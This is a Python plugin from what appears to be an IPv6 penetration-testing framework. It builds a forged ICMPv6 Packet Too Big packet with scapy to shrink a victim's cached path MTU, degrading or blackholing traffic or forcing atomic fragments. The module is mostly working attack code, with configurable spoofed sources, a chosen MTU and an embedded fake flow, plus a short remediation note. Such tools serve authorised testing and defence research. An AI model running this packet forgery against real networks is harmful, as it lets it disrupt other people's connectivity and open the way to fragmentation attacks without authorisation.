"""Forged Packet Too Big - path-MTU blackhole / atomic-fragment attack (survey 2.8).

Root cause: IPv6 routers never fragment; a host learns the path MTU only from ICMPv6
Packet Too Big (type 2) messages (RFC 8201), and it trusts them with almost no
validation. A spoofed PTB lets an off-path attacker shrink a victim's cached path MTU to
any destination:
  * PTB with a small-but->=1280 MTU makes the victim emit undersized packets (degraded
    throughput), or blackholes traffic if the real path then drops nothing to re-learn.
  * PTB with MTU < 1280 makes the victim keep a 1280 MTU but add a Fragment header to
    *every* packet toward that destination (atomic fragments, RFC 6946), the enabler for
    off-path fragmentation attacks that RFC 8021 warns about.
The forged PTB embeds a packet that looks like one the victim sent, so it is accepted.
"""
from __future__ import annotations

from scapy.layers.inet import TCP, UDP
from scapy.layers.inet6 import ICMPv6EchoRequest, ICMPv6PacketTooBig, IPv6
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class PacketTooBigBlackhole(AttackPlugin):
    id = "icmpv6-ptb-blackhole"
    name = "Forged Packet Too Big (PMTU blackhole)"
    category = "icmpv6"
    aliases = ("ptb-blackhole", "ptb", "pmtu")
    description = (
        "Spoof an ICMPv6 Packet Too Big to shrink a victim's path MTU to a destination - "
        "degrading or blackholing traffic, or forcing atomic fragmentation when MTU<1280."
    )
    survey_ref = "2.8"
    rfc_refs = ("RFC 8201", "RFC 4443 Sec 3.2", "RFC 8021", "RFC 6946")
    efficacy = (
        "Only bites a victim that accepts an off-path Packet Too Big without tying it to an "
        "existing flow (no RFC 8201 PMTU validation); flows that validate PMTU or hold a floor "
        "ignore it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("dest", "the far destination whose path MTU to the victim is poisoned",
                         default="2001:db8::1"),
            PluginOption("mtu", "forged path MTU (>=1280 degrades; <1280 forces atomic frags)",
                         default=1280, type=int),
            PluginOption("proto", "embedded offending packet protocol (matches victim flow)",
                         default="icmp6", choices=["icmp6", "tcp", "udp"]),
            PluginOption("sport", "embedded source port when proto is tcp or udp",
                         default=12345, type=int),
            PluginOption("dport", "embedded destination port when proto is tcp or udp",
                         default=443, type=int),
            PluginOption("router-src", "spoofed on-path router IPv6 source (default: dest)",
                         default=None),
            PluginOption("dst-mac", "explicit victim MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        victim = ctx.target_host("2001:db8:aaaa::1")
        dest = ctx.opt("dest", "2001:db8::1")
        router_src = ctx.opt("router-src") or dest
        mtu = int(ctx.opt("mtu", 1280))
        proto = ctx.opt("proto", "icmp6")
        sport = int(ctx.opt("sport", 12345))
        dport = int(ctx.opt("dport", 443))

        if proto == "tcp":
            l4 = TCP(sport=sport, dport=dport, flags="A")
        elif proto == "udp":
            l4 = UDP(sport=sport, dport=dport) / Raw(b"\x00" * 8)
        else:
            l4 = ICMPv6EchoRequest()

        # The "offending" packet the victim supposedly sent toward dest; the host matches
        # the embedded headers to a destination cache entry before updating its PMTU.
        offending = IPv6(src=victim, dst=dest) / l4
        # The error appears to originate from a router on the path toward dest.
        ptb = (IPv6(src=router_src, dst=victim) / ICMPv6PacketTooBig(mtu=mtu) / offending)

        dst_mac = wire.peer_mac(victim, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        return [wire.ether_for(victim, src_mac, dst_mac) / ptb]

    def remediation(self) -> str:
        return (
            "Ignore PTB that claim an MTU below 1280 (RFC 8201 keeps PMTU at 1280); validate "
            "the embedded packet against live flow state; rate-limit and log PMTU changes. "
            "RFC 8021 recommends not generating atomic fragments."
        )
